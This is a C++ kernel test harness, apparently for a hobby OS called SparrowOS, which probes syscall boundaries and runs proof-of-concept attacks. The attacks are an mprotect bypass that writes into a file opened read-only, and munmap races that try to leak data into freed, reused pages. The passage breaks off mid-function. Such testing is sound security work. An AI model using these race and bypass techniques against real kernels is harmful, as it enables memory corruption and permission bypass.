/* ════════════════════════════════════════════════════════════════════════
 * userland/0.1/apps/astra_hijack/main.cpp
 *
 * SparrowOS 0.1 UABI red-team harness (authorized local worktree only).
 * All operations use ordinary ring-3 privilege and the 0.1 int 227 UABI.
 *
 * Modes (argv[1], optional argv[2] = rounds):
 *   probe          boundary / fail-closed checks for ABI attack surfaces
 *   mprotect_ro    V3: O_RDONLY MAP_SHARED + mprotect-to-writable
 *   mmap_race      V1: mmap reserve/install visibility race vs concurrent munmap
 *   usermem_race   V2: user_mem copy against concurrent munmap + tmpfs reuse
 *   symlink_deep   V4: 40-level symlink recursion on 16 KiB kernel priv stack
 *
 * Result markers are printed to fd 1 so kshell `wait` dumps them:
 *   ASTRA_*_PASS / ASTRA_*_FAIL / ASTRA_*_VULN / ASTRA_*_HIT / ASTRA_*_NO_HIT
 * ════════════════════════════════════════════════════════════════════════ */

#include "user_runtime.h"
#include "user_thread.h"
#include "user_cpu.h"
#include "user_printf.h"
#include "user_string.h"
#include "user_errno.h"

namespace {

using u64 = unsigned long;

long raw6(u64 nr, u64 a0, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5)
{
    register u64 r_rax asm("rax") = nr;
    register u64 r_rdi asm("rdi") = a0;
    register u64 r_rsi asm("rsi") = a1;
    register u64 r_rdx asm("rdx") = a2;
    register u64 r_rcx asm("rcx") = a3;
    register u64 r_r8  asm("r8")  = a4;
    register u64 r_r9  asm("r9")  = a5;
    asm volatile("int $227"
                 : "+r"(r_rax)
                 : "r"(r_rdi), "r"(r_rsi), "r"(r_rdx),
                   "r"(r_rcx), "r"(r_r8), "r"(r_r9)
                 : "memory", "cc");
    return (long)r_rax;
}

inline void cpu_relax() { asm volatile("pause" ::: "memory"); }

bool str_eq(const char* a, const char* b)
{
    while (*a != '\0' && *b != '\0' && *a == *b) { ++a; ++b; }
    return *a == *b;
}

u64 parse_u64(const char* s, u64 def)
{
    if (s == nullptr || *s == '\0') return def;
    u64 v = 0;
    int any = 0;
    while (*s != '\0') {
        if (*s < '0' || *s > '9') break;
        v = v * 10 + (u64)(*s - '0');
        ++s;
        any = 1;
    }
    return any ? v : def;
}

/* ────────────────────────────────────────────────────────────────────────
 * probe: negative / boundary cases
 * ──────────────────────────────────────────────────────────────────────── */
u64 g_probe_fail = 0;
u64 g_probe_total = 0;

void check_rc(const char* name, long got, long want)
{
    ++g_probe_total;
    if (got == want) {
        uprintf("ASTRA_PROBE_PASS %s rc=%ld\n", name, got);
    } else {
        ++g_probe_fail;
        uprintf("ASTRA_PROBE_FAIL %s got=%ld want=%ld\n", name, got, want);
    }
}

int mode_probe()
{
    uprintf("ASTRA_PROBE_BEGIN cpu=%u\n", user_cpu_id());

    /* A1: reserved / out-of-range syscall numbers and stale class encoding. */
    check_rc("nr_unused_0xffff", raw6(0xffff, 0, 0, 0, 0, 0, 0), -ENOSYS);
    check_rc("nr_stale_class_hi",
             raw6((1ull << 62) | UABI_SYS_MMAP, 0, 0, 0, 0, 0, 0), -ENOSYS);
    check_rc("nr_max", raw6(~0ull, 0, 0, 0, 0, 0, 0), -ENOSYS);

    /* A2/A8: kernel / non-canonical pointers. */
    const u64 kern = 0xffff800000000000ull;
    check_rc("write_kernel_ptr",
             user_write(1, (const void*)kern, 8), -EFAULT);
    {
        long f = user_openat((int)AT_FDCWD, "/astra_probe_read",
                             O_CREAT | O_RDWR | O_TRUNC, 0644);
        if (f >= 0) {
            (void)user_write((int)f, "ABCDEFGH", 8);
            (void)user_lseek((int)f, 0, SEEK_SET);
        }
        check_rc("read_kernel_ptr",
                 user_read((int)f, (void*)kern, 8), -EFAULT);
        if (f >= 0) (void)user_close((int)f);
    }
    check_rc("open_kernel_path",
             user_openat((int)AT_FDCWD, (const char*)kern, O_RDONLY, 0),
             -EFAULT);
    check_rc("fstat_kernel_dst",
             raw6(LINUX_NR_FSTAT, 0, kern, 0, 0, 0, 0), -EFAULT);

    /* A3: arch_prctl low-canonical + write_u64 strictness. */
    check_rc("arch_set_fs_kernel",
             raw6(LINUX_NR_ARCH_PRCTL, SPARROW_ARCH_SET_FS, kern, 0, 0, 0, 0),
             -EINVAL);
    check_rc("arch_set_gs_kernel",
             raw6(LINUX_NR_ARCH_PRCTL, SPARROW_ARCH_SET_GS, kern, 0, 0, 0, 0),
             -EINVAL);
    check_rc("arch_get_fs_kernel_dst",
             raw6(LINUX_NR_ARCH_PRCTL, SPARROW_ARCH_GET_FS, kern, 0, 0, 0, 0),
             -EFAULT);
    check_rc("arch_bad_code",
             raw6(LINUX_NR_ARCH_PRCTL, 0xdead, 0, 0, 0, 0, 0), -EINVAL);

    /* A4: thread_spawn malformed user context. */
    {
        struct sparrow_thread_ctx bad{};
        bad.rip = (u64)(u64*)&mode_probe;
        bad.rsp = 0x0000000000200000ull; /* valid low canonical, not touched */
        bad.reserved = 1;
        check_rc("spawn_reserved",
                 user_thread_spawn(&bad, 0), -EINVAL);

        bad = {};
        bad.rip = kern;
        bad.rsp = 0x200000;
        check_rc("spawn_kernel_rip",
                 user_thread_spawn(&bad, 0), -EINVAL);

        bad = {};
        bad.rip = (u64)(u64*)&mode_probe;
        bad.rsp = kern;
        check_rc("spawn_kernel_rsp",
                 user_thread_spawn(&bad, 0), -EINVAL);

        bad = {};
        bad.rip = (u64)(u64*)&mode_probe;
        bad.rsp = 0x200001; /* misaligned: rejected by user_task_launch */
        /* Launch-time rejection rolls back the task and maps to -ENOMEM. */
        check_rc("spawn_misaligned_rsp",
                 user_thread_spawn(&bad, 0), -ENOMEM);

        bad = {};
        bad.rip = (u64)(u64*)&mode_probe;
        bad.rsp = 0x200000;
        bad.cpu_mask = 1ull << 63;
        check_rc("spawn_bad_cpu_mask",
                 user_thread_spawn(&bad, 0), -EINVAL);

        bad = {};
        bad.rip = (u64)(u64*)&mode_probe;
        bad.rsp = 0x200000;
        bad.fs_base = kern;
        check_rc("spawn_kernel_fs",
                 user_thread_spawn(&bad, 0), -EINVAL);

        check_rc("spawn_kernel_ctx_ptr",
                 user_thread_spawn((const struct sparrow_thread_ctx*)kern, 0),
                 -EFAULT);
        check_rc("spawn_bad_flags",
                 user_thread_spawn(nullptr, 0x100), -EFAULT);
    }

    /* A7: mmap/munmap/mprotect/brk boundaries. */
    check_rc("mmap_len_overflow",
             raw6(LINUX_NR_MMAP, 0, ~0ull,
                  UABI_PROT_READ | UABI_PROT_WRITE,
                  UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS, ~0ull, 0), -ENOMEM);
    check_rc("mmap_hint_high",
             raw6(LINUX_NR_MMAP, 0x0000800000000000ull, 4096,
                  UABI_PROT_READ, UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS,
                  ~0ull, 0), -ENOMEM);
    check_rc("mmap_fixed",
             raw6(LINUX_NR_MMAP, 0x10000, 4096,
                  UABI_PROT_READ,
                  UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS | UABI_MAP_FIXED,
                  ~0ull, 0), -EOPNOTSUPP);
    check_rc("mmap_anon_shared",
             raw6(LINUX_NR_MMAP, 0, 4096, UABI_PROT_READ,
                  UABI_MAP_SHARED | UABI_MAP_ANONYMOUS, ~0ull, 0),
             -EOPNOTSUPP);
    check_rc("munmap_unaligned",
             user_munmap((void*)0x10001, 4096), -EINVAL);
    check_rc("munmap_len_overflow",
             user_munmap((void*)0x10000, ~0ull), -ENOMEM);
    {
        long hole = user_mmap(nullptr, 4096,
                              UABI_PROT_READ | UABI_PROT_WRITE,
                              UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS, -1, 0);
        if (hole > 0) (void)user_munmap((void*)hole, 4096);
        check_rc("mprotect_hole",
                 user_mprotect((void*)hole, 4096, UABI_PROT_READ), -ENOMEM);
    }
    check_rc("brk_kernel",
             (long)user_brk((void*)kern), -ENOMEM);

    /* A9: futex alignment + bad pointer. */
    check_rc("futex_wake_unaligned",
             raw6(SPARROW_NR_FUTEX_WAKE, 0x10001, 1, 0, 0, 0, 0), -EINVAL);
    check_rc("futex_wait_unaligned",
             raw6(SPARROW_NR_FUTEX_WAIT, 0x10001, 0, 0, 0, 0, 0), -EINVAL);
    check_rc("futex_wait_kernel",
             raw6(SPARROW_NR_FUTEX_WAIT, kern, 0, 0, 0, 0, 0), -EFAULT);

    /* A10: mknod dev truncation guard. */
    check_rc("mknod_dev_high",
             raw6(LINUX_NR_MKNOD, (u64)(u64*)"/astra_probe_node",
                  0100000 | 0600, 0x100000000ull, 0, 0, 0), -EINVAL);

    if (g_probe_fail == 0) {
        uprintf("ASTRA_PROBE_OK total=%lu fails=0\n",
                (unsigned long)g_probe_total);
        return 0;
    }
    uprintf("ASTRA_PROBE_BAD total=%lu fails=%lu\n",
            (unsigned long)g_probe_total, (unsigned long)g_probe_fail);
    return 1;
}

/* ────────────────────────────────────────────────────────────────────────
 * V3: mprotect bypass on O_RDONLY MAP_SHARED file
 * ──────────────────────────────────────────────────────────────────────── */
int mode_mprotect_ro()
{
    uprintf("ASTRA_MPROTECT_RO_BEGIN\n");
    const char* path = "/astra_ro_file";
    long fd = user_openat((int)AT_FDCWD, path,
                          O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (fd < 0) {
        uprintf("ASTRA_MPROTECT_RO_SETUP_FAIL open_rw=%ld\n", fd);
        return 2;
    }
    char orig[4096];
    for (u64 i = 0; i < sizeof orig; ++i)
        orig[i] = (char)('A' + (i % 26));
    long wr = user_write((int)fd, orig, sizeof orig);
    (void)user_close((int)fd);
    if (wr != (long)sizeof orig) {
        uprintf("ASTRA_MPROTECT_RO_SETUP_FAIL write=%ld\n", wr);
        return 2;
    }

    long rofd = user_openat((int)AT_FDCWD, path, O_RDONLY, 0);
    if (rofd < 0) {
        uprintf("ASTRA_MPROTECT_RO_SETUP_FAIL open_ro=%ld\n", rofd);
        return 2;
    }

    /* Control: direct mmap(RW, MAP_SHARED) on O_RDONLY must be -EACCES. */
    long ctl = user_mmap(nullptr, 4096,
                         UABI_PROT_READ | UABI_PROT_WRITE,
                         UABI_MAP_SHARED, rofd, 0);
    uprintf("ASTRA_MPROTECT_RO_CONTROL mmap_rw_rofd=%ld\n", ctl);
    if (ctl > 0) (void)user_munmap((void*)ctl, 4096);

    /* Map read-only, fault the page in, then mprotect it writable. */
    long map = user_mmap(nullptr, 4096, UABI_PROT_READ,
                         UABI_MAP_SHARED, rofd, 0);
    if (map <= 0) {
        uprintf("ASTRA_MPROTECT_RO_SETUP_FAIL mmap_ro=%ld\n", map);
        return 2;
    }
    volatile unsigned char* p = (volatile unsigned char*)map;
    unsigned char before = p[0];
    uprintf("ASTRA_MPROTECT_RO_MAPPED va=0x%lx first=0x%x\n",
            (unsigned long)map, (unsigned)before);

    int mp = user_mprotect((void*)map, 4096,
                           UABI_PROT_READ | UABI_PROT_WRITE);
    uprintf("ASTRA_MPROTECT_RO_MPROTECT rc=%d\n", mp);
    if (mp != 0) {
        uprintf("ASTRA_MPROTECT_RO_BLOCKED rc=%d\n", mp);
        return 1;
    }

    static const char mark[] = "ASTRA_TAMPERED";
    for (u64 i = 0; i < sizeof mark; ++i) p[i] = (unsigned char)mark[i];
    (void)user_msync((void*)map, 4096, 1 /* MS_ASYNC */);

    char back[32];
    __builtin_memset(back, 0, sizeof back);
    long rd = user_pread((int)rofd, back, sizeof mark, 0);
    bool same = true;
    for (u64 i = 0; i < sizeof mark; ++i)
        if ((unsigned char)back[i] != (unsigned char)mark[i]) same = false;
    uprintf("ASTRA_MPROTECT_RO_READBACK n=%ld data=%s match=%d\n",
            rd, back, same ? 1 : 0);
    if (same) {
        uprintf("ASTRA_MPROTECT_RO_VULN mprotect_bypass_readonly_file\n");
        return 0;
    }
    uprintf("ASTRA_MPROTECT_RO_NO_EFFECT\n");
    return 1;
}

/* ────────────────────────────────────────────────────────────────────────
 * V1: mmap reserve/install visibility race
 * ──────────────────────────────────────────────────────────────────────── */
volatile u64 g_mr_target = 0;
volatile u64 g_mr_stop = 0;
volatile u64 g_mr_unmaps = 0;
volatile u64 g_mr_iters = 0;

void mr_hammer(void* arg)
{
    (void)arg;
    while (__atomic_load_n(&g_mr_stop, __ATOMIC_ACQUIRE) == 0) {
        const u64 t = __atomic_load_n(&g_mr_target, __ATOMIC_ACQUIRE);
        if (t != 0) {
            (void)user_munmap((void*)t, 4096);
            __atomic_add_fetch(&g_mr_unmaps, 1, __ATOMIC_RELAXED);
        } else {
            cpu_relax();
        }
    }
}

int mode_mmap_race(int argc, char** argv)
{
    u64 rounds = 2000;
    if (argc >= 3) rounds = parse_u64(argv[2], rounds);
    if (rounds > 20000) rounds = 20000;
    u64 hammers = 1;
    if (argc >= 4) hammers = parse_u64(argv[3], hammers);
    if (hammers < 1) hammers = 1;
    if (hammers > 2) hammers = 2;

    uprintf("ASTRA_MMAP_RACE_BEGIN rounds=%lu hammers=%lu cpus=6\n",
            (unsigned long)rounds, (unsigned long)hammers);

    u_thread h1{}, h2{};
    long t1 = u_thread_create(&h1, mr_hammer, nullptr, 64 * 1024, 0, 1ull << 1);
    long t2 = 0;
    if (hammers == 2)
        t2 = u_thread_create(&h2, mr_hammer, nullptr, 64 * 1024, 0,
                             1ull << 2);
    uprintf("ASTRA_MMAP_RACE_THREADS t1=%ld t2=%ld\n", t1, t2);
    if (t1 <= 0 || (hammers == 2 && t2 <= 0)) return 2;

    __atomic_store_n(&g_mr_stop, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_mr_target, 0, __ATOMIC_RELEASE);

    u64 last = 0;
    u64 errs = 0;
    u64 i = 0;
    for (; i < rounds; ++i) {
        (void)user_nanosleep(1000); /* let both hammer threads reach target */
        const long r = user_mmap(nullptr, 4096,
                                 UABI_PROT_READ | UABI_PROT_WRITE,
                                 UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS,
                                 -1, 0);
        if (r <= 0) {
            ++errs;
            if (errs >= 8) break;
            continue;
        }
        last = (u64)r;
        /* Predict the next fast-path address before entering the next mmap. */
        __atomic_store_n(&g_mr_target, last + 4096, __ATOMIC_RELEASE);
        __atomic_add_fetch(&g_mr_iters, 1, __ATOMIC_RELAXED);
    }

    __atomic_store_n(&g_mr_stop, 1, __ATOMIC_RELEASE);
    (void)u_thread_join(&h1);
    if (hammers == 2) (void)u_thread_join(&h2);

    uprintf("ASTRA_MMAP_RACE_END iters=%lu errs=%lu unmaps=%lu last=0x%lx\n",
            (unsigned long)__atomic_load_n(&g_mr_iters, __ATOMIC_RELAXED),
            (unsigned long)errs,
            (unsigned long)__atomic_load_n(&g_mr_unmaps, __ATOMIC_RELAXED),
            (unsigned long)last);
    if (errs == 0)
        uprintf("ASTRA_MMAP_RACE_NO_PANIC rounds=%lu\n",
                (unsigned long)i);
    else
        uprintf("ASTRA_MMAP_RACE_ERR seen=%lu\n", (unsigned long)errs);
    return errs == 0 ? 0 : 1;
}

/* ────────────────────────────────────────────────────────────────────────
 * Concurrent munmap on the same VMA (two ring-3 threads, same process)
 * ──────────────────────────────────────────────────────────────────────── */
volatile u64 g_umr_gen = 0;
volatile u64 g_umr_stop = 0;
volatile u64 g_umr_va = 0;
volatile u64 g_umr_arrive = 0;
volatile u64 g_umr_done = 0;

void umr_worker(void* arg)
{
    (void)arg;
    u64 seen = 0;
    while (__atomic_load_n(&g_umr_stop, __ATOMIC_ACQUIRE) == 0) {
        const u64 gen = __atomic_load_n(&g_umr_gen, __ATOMIC_ACQUIRE);
        if (gen == seen) { cpu_relax(); continue; }
        seen = gen;
        __atomic_add_fetch(&g_umr_arrive, 1, __ATOMIC_ACQ_REL);
        while (__atomic_load_n(&g_umr_arrive, __ATOMIC_ACQUIRE) < 2) {
            if (__atomic_load_n(&g_umr_stop, __ATOMIC_ACQUIRE) != 0) break;
            cpu_relax();
        }
        (void)user_munmap((void*)__atomic_load_n(&g_umr_va,
                                                  __ATOMIC_ACQUIRE), 4096);
        __atomic_add_fetch(&g_umr_done, 1, __ATOMIC_ACQ_REL);
    }
}

int mode_munmap_race(int argc, char** argv)
{
    u64 rounds = 1000;
    if (argc >= 3) rounds = parse_u64(argv[2], rounds);
    if (rounds > 20000) rounds = 20000;
    uprintf("ASTRA_MUNMAP_RACE_BEGIN rounds=%lu\n", (unsigned long)rounds);

    u_thread h1{}, h2{};
    long t1 = u_thread_create(&h1, umr_worker, nullptr, 64 * 1024, 0, 1ull << 1);
    long t2 = u_thread_create(&h2, umr_worker, nullptr, 64 * 1024, 0, 1ull << 2);
    if (t1 <= 0 || t2 <= 0) return 2;
    __atomic_store_n(&g_umr_stop, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_umr_gen, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_umr_arrive, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_umr_done, 0, __ATOMIC_RELEASE);

    u64 i = 0;
    for (; i < rounds; ++i) {
        const long v = user_mmap(nullptr, 4096,
                                 UABI_PROT_READ | UABI_PROT_WRITE,
                                 UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS,
                                 -1, 0);
        if (v <= 0) break;
        *(volatile unsigned char*)v = 0x5A;
        __atomic_store_n(&g_umr_arrive, 0, __ATOMIC_RELEASE);
        __atomic_store_n(&g_umr_done, 0, __ATOMIC_RELEASE);
        __atomic_store_n(&g_umr_va, (u64)v, __ATOMIC_RELEASE);
        __atomic_store_n(&g_umr_gen, i + 1, __ATOMIC_RELEASE);
        while (__atomic_load_n(&g_umr_done, __ATOMIC_ACQUIRE) < 2)
            cpu_relax();
    }
    __atomic_store_n(&g_umr_stop, 1, __ATOMIC_RELEASE);
    (void)u_thread_join(&h1);
    (void)u_thread_join(&h2);
    uprintf("ASTRA_MUNMAP_RACE_END rounds=%lu survived=1\n",
            (unsigned long)i);
    return 0;
}

/* ────────────────────────────────────────────────────────────────────────
 * V2: user_mem write_span vs munmap + tmpfs page reuse
 * ──────────────────────────────────────────────────────────────────────── */
volatile u64 g_um_gen = 0;
volatile u64 g_um_stop = 0;
volatile u64 g_um_v_done = 0;
volatile u64 g_um_u_done = 0;
volatile u64 g_um_v_va = 0;
volatile u64 g_um_round = 0;
volatile u64 g_um_seq = 0;
volatile u64 g_um_target = 0;
volatile u64 g_um_spin = 0;
volatile u64 g_um_v_calls = 0;
volatile long g_um_v_res = 0;
volatile long g_um_u_ur = 0;
volatile long g_um_u_wr = 0;
volatile u64 g_um_seen_gen_u = 0;
volatile u64 g_um_v_ready = 0;
volatile u64 g_um_u_ready = 0;
volatile u64 g_um_u_stage = 0;
volatile u64 g_um_v_cpu = 0;
volatile u64 g_um_u_cpu = 0;
volatile u64 g_um_u_gen_obs = 0;
volatile u64 g_um_u_target_obs = 0;
volatile u64 g_um_u_seq_obs = 0;
volatile u64 g_um_v_va_obs = 0;
volatile u64 g_um_u_va_obs = 0;
static int g_um_src_fd = -1;
static int g_um_dst_fd = -1;

void um_victim(void* arg)
{
    (void)arg;
    __atomic_store_n(&g_um_v_cpu, user_cpu_id(), __ATOMIC_RELAXED);
    __atomic_store_n(&g_um_v_ready, 1, __ATOMIC_RELEASE);
    u64 seen = 0;
    while (__atomic_load_n(&g_um_stop, __ATOMIC_ACQUIRE) == 0) {
        u64 gen = __atomic_load_n(&g_um_gen, __ATOMIC_ACQUIRE);
        if (gen == seen) { cpu_relax(); continue; }
        seen = gen;

        const u64 va = __atomic_load_n(&g_um_v_va, __ATOMIC_ACQUIRE);
        __atomic_store_n(&g_um_v_va_obs, va, __ATOMIC_RELAXED);
        u64 calls = 0;
        u64 seq = 0;
        long last = 0;
        for (;;) {
            if (__atomic_load_n(&g_um_stop, __ATOMIC_ACQUIRE) != 0) break;
            ++seq;
            __atomic_store_n(&g_um_seq, seq, __ATOMIC_RELEASE);
            const long r = user_pread(g_um_src_fd, (void*)va, 1024, 0);
            ++calls;
            if (r == 1024) {
                if (calls > 1000) { last = r; break; }
                continue;
            }
            last = r;
            break;
        }
        __atomic_store_n(&g_um_v_calls, calls, __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_v_res, last, __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_v_done, gen, __ATOMIC_RELEASE);
    }
}

void um_unmapper(void* arg)
{
    (void)arg;
    __atomic_store_n(&g_um_u_cpu, user_cpu_id(), __ATOMIC_RELAXED);
    __atomic_store_n(&g_um_u_ready, 1, __ATOMIC_RELEASE);
    u64 seen = 0;
    while (__atomic_load_n(&g_um_stop, __ATOMIC_ACQUIRE) == 0) {
        u64 gen = __atomic_load_n(&g_um_gen, __ATOMIC_ACQUIRE);
        if (gen == seen) { cpu_relax(); continue; }
        seen = gen;
        __atomic_store_n(&g_um_u_stage, 1, __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_u_gen_obs, gen, __ATOMIC_RELAXED);

        const u64 target = __atomic_load_n(&g_um_target, __ATOMIC_ACQUIRE);
        __atomic_store_n(&g_um_u_target_obs, target, __ATOMIC_RELAXED);
        while (__atomic_load_n(&g_um_seq, __ATOMIC_ACQUIRE) < target) {
            if (__atomic_load_n(&g_um_stop, __ATOMIC_ACQUIRE) != 0) break;
            cpu_relax();
        }
        __atomic_store_n(&g_um_u_seq_obs,
                         __atomic_load_n(&g_um_seq, __ATOMIC_RELAXED),
                         __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_u_stage, 2, __ATOMIC_RELAXED);
        const u64 spin = __atomic_load_n(&g_um_spin, __ATOMIC_ACQUIRE);
        for (u64 j = 0; j < spin; ++j) cpu_relax();

        const u64 va = __atomic_load_n(&g_um_v_va, __ATOMIC_ACQUIRE);
        __atomic_store_n(&g_um_u_va_obs, va, __ATOMIC_RELAXED);
        const u64 rnd = __atomic_load_n(&g_um_round, __ATOMIC_ACQUIRE);

        const long ur = user_munmap((void*)va, 4096);
        __atomic_store_n(&g_um_u_stage, 3, __ATOMIC_RELAXED);
        unsigned char one = 0xCC;
        /* Allocate a fresh 4 KiB tmpfs file page. Writing at page tail leaves
         * bytes [0,1024) zero/untouched for the dangling copy to overwrite. */
        const long wr = user_pwrite(g_um_dst_fd, &one, 1,
                                    (long)(rnd * 4096 + 4090));
        __atomic_store_n(&g_um_u_ur, ur, __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_u_wr, wr, __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_u_done, gen, __ATOMIC_RELEASE);
        __atomic_store_n(&g_um_seen_gen_u, gen, __ATOMIC_RELAXED);
        __atomic_store_n(&g_um_u_stage, 4, __ATOMIC_RELAXED);
    }
}

u64 g_um_rng = 0x9e3779b97f4a7c15ull;

u64 rng_next()
{
    u64 x = g_um_rng;
    x ^= x << 13;
    x ^= x >> 7;
    x ^= x << 17;
    g_um_rng = x;
    return x;
}

int mode_usermem_race(int argc, char** argv)
{
    u64 rounds = 2000;
    if (argc >= 3) rounds = parse_u64(argv[2], rounds);
    if (rounds > 20000) rounds = 20000;

    uprintf("ASTRA_USERMEM_RACE_BEGIN rounds=%lu\n",
            (unsigned long)rounds);

    static const char kMagic[] = "ASTRA_STALE_5A!";
    constexpr u64 kMagicLen = sizeof(kMagic) - 1;

    long src = user_openat((int)AT_FDCWD, "/astra_us_src",
                           O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (src < 0) {
        uprintf("ASTRA_USERMEM_RACE_SETUP_FAIL src_open=%ld\n", src);
        return 2;
    }
    unsigned char pat[1024];
    for (u64 i = 0; i < sizeof pat; ++i)
        pat[i] = (unsigned char)kMagic[i % kMagicLen];
    long pw = user_write((int)src, pat, sizeof pat);
    (void)user_close((int)src);
    if (pw != (long)sizeof pat) {
        uprintf("ASTRA_USERMEM_RACE_SETUP_FAIL src_write=%ld\n", pw);
        return 2;
    }
    long src_ro = user_openat((int)AT_FDCWD, "/astra_us_src", O_RDONLY, 0);
    long dst = user_openat((int)AT_FDCWD, "/astra_us_dst",
                           O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (src_ro < 0 || dst < 0) {
        uprintf("ASTRA_USERMEM_RACE_SETUP_FAIL src_ro=%ld dst=%ld\n",
                src_ro, dst);
        return 2;
    }
    g_um_src_fd = (int)src_ro;
    g_um_dst_fd = (int)dst;

    u_thread hv{}, hu{};
    long tv = u_thread_create(&hv, um_victim, nullptr, 64 * 1024, 0,
                              1ull << 2);
    long tu = u_thread_create(&hu, um_unmapper, nullptr, 64 * 1024, 0,
                              1ull << 3);
    if (tv <= 0 || tu <= 0) {
        uprintf("ASTRA_USERMEM_RACE_THREADS tv=%ld tu=%ld FAIL\n", tv, tu);
        return 2;
    }
    while (__atomic_load_n(&g_um_v_ready, __ATOMIC_ACQUIRE) == 0 ||
           __atomic_load_n(&g_um_u_ready, __ATOMIC_ACQUIRE) == 0) {
        cpu_relax();
    }
    uprintf("ASTRA_USERMEM_RACE_THREADS tv=%ld tu=%ld vcpu=%lu ucpu=%lu\n",
            tv, tu,
            (unsigned long)__atomic_load_n(&g_um_v_cpu, __ATOMIC_RELAXED),
            (unsigned long)__atomic_load_n(&g_um_u_cpu, __ATOMIC_RELAXED));

    __atomic_store_n(&g_um_stop, 0, __ATOMIC_RELEASE);
    __atomic_store_n(&g_um_gen, 0, __ATOMIC_RELEASE);

    unsigned char checkbuf[1024];
    const u64 spin_max = 20000;
    u64 hits = 0;
    u64 setup_errs = 0;
    u64 i = 0;

    for (; i < rounds; ++i) {
        const long victim = user_mmap(nullptr, 4096,
                                      UABI_PROT_READ | UABI_PROT_WRITE,
                                      UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS,
                                      -1, 0);
        if (victim <= 0) {
            ++setup_errs;
            if (setup_errs >= 8) break;
            continue;
        }
        volatile unsigned char* vp = (volatile unsigned char*)victim;
        vp[0] = 0x5A; /* fault the PTE in + RW */

        const u64 gen = i + 1;
        const u64 target = 8 + (rng_next() % 32);
        const u64 spin = rng_next() % (spin_max + 1);
        __atomic_store_n(&g_um_seq, 0, __ATOMIC_RELEASE);
        __atomic_store_n(&g_um_v_va, (u64)victim, __ATOMIC_RELEASE);
        __atomic_store_n(&g_um_round, i, __ATOMIC_RELEASE);
        __atomic_store_n(&g_um_target, target, __ATOMIC_RELEASE);
        __atomic_store_n(&g_um_spin, spin, __ATOMIC_RELEASE);
        __atomic_store_n(&g_um_gen, gen, __ATOMIC_RELEASE);

        while (__atomic_load_n(&g_um_v_done, __ATOMIC_ACQUIRE) != gen ||
               __atomic_load_n(&g_um_u_done, __ATOMIC_ACQUIRE) != gen) {
            cpu_relax();
        }

        for (u64 k = 0; k < sizeof checkbuf; ++k) checkbuf[k] = 0;
        const long rd = user_pread(g_um_dst_fd, checkbuf, 1024,
                                   (long)(i * 4096));
        if (rd > 0) {
            for (u64 off = 0; off + kMagicLen <= (u64)rd; ++off) {
                bool m = true;
                for (u64 j = 0; j < kMagicLen; ++j) {
                    if (checkbuf[off + j] != (unsigned char)kMagic[j]) {
                        m = false;
                        break;
                    }
                }
                if (m) {
                    ++hits;
                    uprintf("ASTRA_USERMEM_RACE_HIT round=%lu off=%lu "
                            "victim=0x%lx target=%lu spin=%lu vcalls=%lu "
                            "vres=%ld ur=%ld wr=%ld b0=%02x b1=%02x b2=%02x "
                            "b3=%02x\n",
                            (unsigned long)i, (unsigned long)off,
                            (unsigned long)victim, (unsigned long)target,
                            (unsigned long)spin,
                            (unsigned long)__atomic_load_n(&g_um_v_calls,
                                                           __ATOMIC_RELAXED),
                            __atomic_load_n(&g_um_v_res, __ATOMIC_RELAXED),
                            __atomic_load_n(&g_um_u_ur, __ATOMIC_RELAXED),
                            __atomic_load_n(&g_um_u_wr, __ATOMIC_RELAXED),
                            (unsigned)checkbuf[0], (unsigned)checkbuf[1],
                            (unsigned)checkbuf[2], (unsigned)checkbuf[3]);
                    uprintf("ASTRA_USERMEM_RACE_USTAGE stage=%lu\n",
                            (unsigned long)__atomic_load_n(&g_um_u_stage,
                                                           __ATOMIC_RELAXED));
                    break;
                }
            }
        }
        if (i < 2) {
            uprintf("ASTRA_USERMEM_RACE_ROUND round=%lu victim=0x%lx "
                    "target=%lu spin=%lu vcalls=%lu vres=%ld seq=%lu "
                    "ustage=%lu ugen=%lu utarget=%lu useq=%lu uva=0x%lx "
                    "vva=0x%lx ur=%ld wr=%ld\n",
                    (unsigned long)i, (unsigned long)victim,
                    (unsigned long)target, (unsigned long)spin,
                    (unsigned long)__atomic_load_n(&g_um_v_calls,
                                                   __ATOMIC_RELAXED),
                    __atomic_load_n(&g_um_v_res, __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_seq,
                                                   __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_u_stage,
                                                   __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_u_gen_obs,
                                                   __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_u_target_obs,
                                                   __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_u_seq_obs,
                                                   __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_u_va_obs,
                                                   __ATOMIC_RELAXED),
                    (unsigned long)__atomic_load_n(&g_um_v_va_obs,
                                                   __ATOMIC_RELAXED),
                    __atomic_load_n(&g_um_u_ur, __ATOMIC_RELAXED),
                    __atomic_load_n(&g_um_u_wr, __ATOMIC_RELAXED));
        }
        if (hits != 0) { ++i; break; }

        if ((i % 250) == 250 - 1) {
            uprintf("ASTRA_USERMEM_RACE_PROGRESS round=%lu hits=0\n",
                    (unsigned long)i);
        }
    }

    __atomic_store_n(&g_um_stop, 1, __ATOMIC_RELEASE);
    (void)u_thread_join(&hv);
    (void)u_thread_join(&hu);

    if (hits != 0) {
        uprintf("ASTRA_USERMEM_RACE_VULN hits=%lu rounds=%lu\n",
                (unsigned long)hits, (unsigned long)i);
        return 0;
    }
